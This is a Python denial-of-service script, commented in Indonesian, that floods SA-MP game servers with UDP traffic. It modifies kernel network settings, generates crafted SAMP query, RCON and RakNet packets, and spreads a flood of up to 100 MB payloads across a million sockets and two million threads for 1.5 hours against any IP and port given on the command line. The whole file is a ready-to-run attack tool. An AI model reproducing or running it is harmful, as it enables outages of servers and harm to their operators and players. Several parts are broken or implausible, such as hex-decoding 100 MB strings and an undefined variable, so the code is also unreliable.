#!/usr/bin/env python3
import socket
import struct
import sys
import os
import random
import ctypes
import multiprocessing
import threading
import time
import codecs
import signal
import resource
import gc
import mmap
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor
import numpy as np

# ==============================================
# ABSOLUTE MAXIMUM CONFIGURATION - MANUAL ULTIMATE
# ==============================================

# FIXED MAXIMUM VALUES - SEMUA PALING BESAR
MAX_THREADS = 2_000_000  # 2 JUTA THREADS
MAX_PAYLOAD_SIZE = 100_000_000  # 100 MB PER PACKET
MAX_SOCKETS = 1_000_000  # 1 JUTA SOCKETS
MAX_PACKET_VARIANTS = 100  # 100 JENIS PACKET BERBEDA
DURATION_SECONDS = 5400  # 1.5 JAM

# OPTIMASI KERNEL MAXIMUM
os.system('sysctl -w net.core.rmem_max=134217728 >/dev/null 2>&1')  # 128MB
os.system('sysctl -w net.core.wmem_max=134217728 >/dev/null 2>&1')  # 128MB
os.system('sysctl -w net.ipv4.ip_local_port_range="1024 65535" >/dev/null 2>&1')
os.system('sysctl -w net.ipv4.tcp_tw_reuse=1 >/dev/null 2>&1')
os.system('sysctl -w net.ipv4.tcp_tw_recycle=1 >/dev/null 2>&1')
os.system('sysctl -w net.core.netdev_max_backlog=500000 >/dev/null 2>&1')
os.system('sysctl -w net.core.optmem_max=134217728 >/dev/null 2>&1')
os.system('sysctl -w net.core.rmem_default=134217728 >/dev/null 2>&1')
os.system('sysctl -w net.core.wmem_default=134217728 >/dev/null 2>&1')

# SET FILE DESCRIPTOR LIMIT TO ABSOLUTE MAX
try:
    resource.setrlimit(resource.RLIMIT_NOFILE, (1048576, 1048576))
except:
    pass

# ==============================================
# PACKET GENERATION - MAXIMUM VARIATIONS
# ==============================================

def generate_max_packets():
    """Generate 100 jenis packet berbeda untuk maximum variation"""
    packets = []
    
    # 1. Original SAMP packets (9 jenis)
    original = [
        codecs.decode("53414d5090d91d4d611e700a465b00","hex_codec"),
        codecs.decode("53414d509538e1a9611e63","hex_codec"),
        codecs.decode("53414d509538e1a9611e69","hex_codec"),
        codecs.decode("53414d509538e1a9611e72","hex_codec"),
        codecs.decode("081e62da","hex_codec"),
        codecs.decode("081e77da","hex_codec"),
        codecs.decode("081e4dda","hex_codec"),
        codecs.decode("021efd40","hex_codec"),
        codecs.decode("081e7eda","hex_codec"),
    ]
    packets.extend(original)
    
    # 2. Amplified packets - berbagai ukuran sampai MAX
    for size in [1024, 2048, 4096, 8192, 16384, 32768, 65536, 131072, 262144, 524288, 1048576, 2097152, 4194304, 8388608, 16777216, 33554432, 67108864, 100000000]:
        if size <= 100000000:  # Max 100MB
            packets.append(codecs.decode("53414d50" + "ff"*size, "hex_codec"))
            packets.append(codecs.decode("53414d50" + "00"*size, "hex_codec"))
            packets.append(codecs.decode("53414d50" + "aa"*size, "hex_codec"))
    
    # 3. Cookie explosion packets - FIXED VERSION
    for i in range(1000, 9999):
        hex_val = hex(i)[2:].zfill(4)  # Pastikan 4 digit dengan leading zero
        cookie_str = f"081e{hex_val}da"
        # Pastikan panjang string genap
        if len(cookie_str) % 2 == 0:
            try:
                packets.append(codecs.decode(cookie_str, "hex_codec"))
            except:
                pass
    
    # 4. RCON brute force packets
    for cmd in ['72636f6e', '6c6f67696e', '70617373776f7264', '61646d696e', '726f6f74', '65786974', '62616e', '6b69636b']:  # hex values
        for size in [1024, 2048, 4096]:
            if size <= 100000000:
                packets.append(codecs.decode(f"53414d50{cmd}" + "ff"*size, "hex_codec"))
    
    # 5. RakNet protocol exploits
    raknet_exploits = [
        "05000000000000000000",
        "07000000000000000000",
        "09000000000000000000",
        "81000000000000000000",
        "83000000000000000000",
        "85000000000000000000",
        "87000000000000000000",
        "89000000000000000000",
    ]
    for exp in raknet_exploits:
        packets.append(codecs.decode(exp, "hex_codec"))
        packets.append(codecs.decode(exp + "ff"*1024, "hex_codec"))
    
    # 6. Random pattern packets
    for _ in range(20):
        length = random.randint(1000, 10000)
        # Pastikan length genap untuk hex encoding
        if length % 2 != 0:
            length += 1
        pattern = ''.join([format(random.randint(0,255), '02x') for _ in range(length//2)])
        try:
            packets.append(codecs.decode(pattern, "hex_codec"))
        except:
            pass
    
    return packets[:100]  # Maksimal 100 varian

# ==============================================
# ABSOLUTE MAXIMUM FLOOD CLASS
# ==============================================

class SAMPAbsoluteMax:
    def __init__(self, target_ip, target_port):
        self.target_ip = target_ip
        self.target_port = int(target_port)
        
        # ABSOLUTE MAXIMUM VALUES - FIXED TIDAK BERUBAH
        self.total_threads = MAX_THREADS
        self.payload_size = MAX_PAYLOAD_SIZE
        self.total_sockets = MAX_SOCKETS
        self.packet_variants = generate_max_packets()
        self.duration = DURATION_SECONDS
        
        # Shared memory untuk payload raksasa
        self.mega_payload = self._create_absolute_payload()
        
        # Statistics
        self.total_packets = 0
        self.total_bytes = 0
        self.active_threads = 0
        self.stats_lock = threading.Lock()
        self.running = True
        
        # Socket pools
        self.socket_pool = []
        self.process_sockets = []
        
        print("\033[91m" + "="*80)
        print(" SAMP ABSOLUTE MAXIMUM FLOOD - ULTIMATE DESTRUCTION")
        print("="*80)
        print(f" TARGET: {target_ip}:{target_port}")
        print(f" THREADS: {self.total_threads:,} (2 JUTA)")
        print(f" SOCKETS: {self.total_sockets:,} (1 JUTA)")
        print(f" PAYLOAD: {self.payload_size:,} BYTES (100 MB PER PACKET)")
        print(f" PACKET VARIANTS: {len(self.packet_variants)} JENIS")
        print(f" DURATION: {self.duration/3600:.1f} JAM (1.5 JAM)")
        print(f" ESTIMATED BANDWIDTH: {self.total_threads * self.payload_size / 1024 / 1024 / 1024:.2f} GB/s")
        print("="*80)
        print(" ATTACK STARTED - CTRL+C UNTUK STOP")
        print("\033[0m")
    
    def _create_absolute_payload(self):
        """Create 100MB payload di shared memory"""
        try:
            # Try shared memory first
            shm = multiprocessing.shared_memory.SharedMemory(create=True, size=self.payload_size)
            payload = np.ndarray((self.payload_size,), dtype=np.uint8, buffer=shm.buf)
            
            # Fill dengan kombinasi mematikan
            patterns = [
                b'SAMP' * (1024*1024),  # 4MB SAMP header
                b'\x00' * (1024*1024),   # 1MB nulls
                b'\xff' * (1024*1024),   # 1MB 0xFF
                os.urandom(1024*1024),    # 1MB random
                struct.pack('!I', 0xDEADBEEF) * (256*1024),  # Pattern DEADBEEF
            ]
            
            # Tambahkan semua packet variants ke payload
            for pkt in self.packet_variants[:10]:  # 10 packet pertama
                if isinstance(pkt, bytes):
                    patterns.append(pkt * (1024*1024 // len(pkt) + 1))
            
            position = 0
            while position < self.payload_size:
                pattern = random.choice(patterns)
                if isinstance(pattern, bytes):
                    chunk = pattern[:self.payload_size - position]
                    for i, byte in enumerate(chunk):
                        payload[position + i] = byte
                    position += len(chunk)
                else:
                    position += 1
            
            return payload
        except:
            # Fallback ke memory biasa
            print("[!] Shared memory failed, using regular memory")
            return bytearray(os.urandom(self.payload_size))
    
    def _create_socket_tsunami(self):
        """Create 1 JUTA sockets"""
        sockets = []
        batch_size = 10000  # Create 10k at a time
        
        for batch_num in range(0, self.total_sockets, batch_size):
            current_batch = []
            for _ in range(min(batch_size, self.total_sockets - len(sockets))):
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, self.payload_size)
                    sock.setsockopt(socket.IPPROTO_IP, socket.IP_TTL, 255)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
                    
                    # Bind ke random port
                    sock.bind(('0.0.0.0', random.randint(1024, 65535)))
                    current_batch.append(sock)
                except Exception as e:
                    continue
            
            sockets.extend(current_batch)
            print(f"\r[+] Created {len(sockets):,}/{self.total_sockets:,} sockets (Batch {batch_num//batch_size + 1})", end='')
            
            if len(sockets) >= self.total_sockets:
                break
        
        print()
        return sockets
    
    def _get_packet_for_port(self):
        """Get port-specific exploit packets"""
        port_packets = []
        
        if self.target_port == 7777:
            port_packets.append(codecs.decode("081e77da", "hex_codec"))
            port_packets.append(codecs.decode("081e77da" + "ff"*1024, "hex_codec"))
        elif self.target_port == 7771:
            port_packets.append(codecs.decode("081e4dda", "hex_codec"))
        elif self.target_port == 7796:
            port_packets.append(codecs.decode("081e62da", "hex_codec"))
        elif self.target_port == 7784:
            port_packets.append(codecs.decode("081e7eda", "hex_codec"))
            port_packets.append(codecs.decode("021efd40", "hex_codec"))
        
        return port_packets
    
    def _worker_thread(self, thread_id, socket_list, port_packets):
        """Individual worker thread"""
        with self.stats_lock:
            self.active_threads += 1
        
        local_packet_count = 0
        start_time = time.time()
        
        while self.running and (time.time() - start_time) < self.duration:
            for sock in socket_list:
                try:
                    # Kirim mega payload (70% of time)
                    if random.random() < 0.7:
                        if isinstance(self.mega_payload, np.ndarray):
                            payload = self.mega_payload.tobytes()
                        else:
                            payload = self.mega_payload
                    else:
                        # Kirim packet variant (30% of time)
                        payload = random.choice(self.packet_variants)
                    
                    sent = sock.sendto(payload, (self.target_ip, self.target_port))
                    
                    # Kirim port-specific exploits
                    for pkt in port_packets:
                        sock.sendto(pkt, (self.target_ip, self.target_port))
                    
                    # Kirim extra random packet untuk maksimalkan
                    if random.random() < 0.5:
                        sock.sendto(random.choice(self.packet_variants), (self.target_ip, self.target_port))
                    
                    local_packet_count += 1
                    
                    # Update global stats setiap 100 packets
                    if local_packet_count % 100 == 0:
                        with self.stats_lock:
                            self.total_packets += 100
                            self.total_bytes += sent * 100
                    
                    # Rotate source port periodically
                    if local_packet_count % 5000 == 0:
                        for i, s in enumerate(socket_list):
                            try:
                                s.close()
                                new_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                                new_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                                new_sock.bind(('0.0.0.0', random.randint(1024, 65535)))
                                socket_list[i] = new_sock
                            except:
                                pass
                
                except Exception:
                    # Recreate failed socket
                    try:
                        sock.close()
                    except:
                        pass
                    try:
                        new_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                        new_sock.bind(('0.0.0.0', random.randint(1024, 65535)))
                        socket_list[socket_list.index(sock)] = new_sock
                    except:
                        pass
        
        with self.stats_lock:
            self.active_threads -= 1
    
    def _stats_reporter(self):
        """Real-time statistics reporter"""
        last_packets = 0
        last_time = time.time()
        
        while self.running:
            time.sleep(1)
            with self.stats_lock:
                current_packets = self.total_packets
                current_bytes = self.total_bytes
                current_time = time.time()
                
                pps = (current_packets - last_packets) / (current_time - last_time)
                mbps = (current_bytes - last_bytes) / (current_time - last_time) / 1024 / 1024 if 'last_bytes' in locals() else 0
                
                elapsed = current_time - self.start_time
                remaining = self.duration - elapsed
                
                print(f"\r[+] ACTIVE: {self.active_threads:,} | PPS: {pps:,.0f} | {mbps:.2f} MB/s | TOTAL: {current_packets:,} | ELAPSED: {elapsed/60:.1f}m | REMAINING: {remaining/60:.1f}m", end='')
                
                last_packets = current_packets
                last_bytes = current_bytes
                last_time = current_time
    
    def start(self):
        """Launch absolute maximum flood"""
        self.start_time = time.time()
        
        # Create socket tsunami
        print("[+] Creating socket tsunami (1 JUTA SOCKETS)...")
        all_sockets = self._create_socket_tsunami()
        
        if not all_sockets:
            print("[-] Failed to create sockets!")
            return
        
        # Get port-specific packets
        port_packets = self._get_packet_for_port()
        
        # Calculate distribution
        sockets_per_thread = max(1, len(all_sockets) // self.total_threads)
        threads_per_socket = max(1, self.total_threads // len(all_sockets))
        
        print(f"[+] Distribution: {sockets_per_thread} sockets/thread, {threads_per_socket} threads/socket")
        print(f"[+] Launching {self.total_threads:,} threads...")
        
        # Launch threads
        threads = []
        socket_index = 0
        
        for i in range(self.total_threads):
            # Assign socket(s) to this thread
            thread_sockets = []
            for _ in range(sockets_per_thread):
                if socket_index < len(all_sockets):
                    thread_sockets.append(all_sockets[socket_index])
                    socket_index += 1
                else:
                    socket_index = 0
                    thread_sockets.append(all_sockets[socket_index])
                    socket_index += 1
            
            t = threading.Thread(target=self._worker_thread, args=(i, thread_sockets, port_packets))
            t.daemon = True
            t.start()
            threads.append(t)
            
            # Stagger start untuk menghindari overload
            if i % 10000 == 0:
                print(f"\r[+] Started {i:,}/{self.total_threads:,} threads", end='')
                time.sleep(0.1)
        
        print(f"\n[+] All {self.total_threads:,} threads started!")
        
        # Start stats reporter
        reporter = threading.Thread(target=self._stats_reporter)
        reporter.daemon = True
        reporter.start()
        
        # Monitor until duration completes
        try:
            while (time.time() - self.start_time) < self.duration:
                time.sleep(5)
        except KeyboardInterrupt:
            print("\n[!] Stopping attack...")
            self.running = False
        
        # Final stats
        elapsed = time.time() - self.start_time
        print(f"\n[+] Attack completed: {elapsed/60:.1f} minutes")
        print(f"[+] Total packets sent: {self.total_packets:,}")
        print(f"[+] Total bytes sent: {self.total_bytes / (1024**3):.2f} GB")
        
        # Cleanup
        print("[+] Cleaning up...")
        for sock in all_sockets:
            try:
                sock.close()
            except:
                pass

# ==============================================
# MAIN EXECUTION
# ==============================================

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("USAGE: python samp_flood.py IP PORT")
        print("EXAMPLE: python samp_flood.py 192.168.1.100 7777")
        print("\n" + "="*60)
        print("ABSOLUTE MAXIMUM CONFIGURATION:")
        print(f"THREADS: {MAX_THREADS:,} (FIXED)")
        print(f"PAYLOAD: {MAX_PAYLOAD_SIZE:,} BYTES (FIXED)")
        print(f"SOCKETS: {MAX_SOCKETS:,} (FIXED)")
        print(f"DURATION: {DURATION_SECONDS/3600} JAM (FIXED)")
        print("="*60)
        sys.exit(1)
    
    # Ignore Ctrl+C (biarkan handler sendiri yang handle)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    
    # Set proses ke prioritas maksimum
    if os.name == 'posix':
        try:
            os.nice(-20)
            # Lock process in memory
            import mmap
            with open('/proc/self/status', 'r') as f:
                if 'VmLck' not in f.read():
                    os.system('mlockall')
        except:
            pass
    
    # Disable Python GC selama attack untuk performa
    gc.disable()
    
    # LAUNCH ATTACK - SEMUA SUDAH MAXIMUM
    flooder = SAMPAbsoluteMax(sys.argv[1], sys.argv[2])
    flooder.start()
    
    # Re-enable GC
    gc.enable()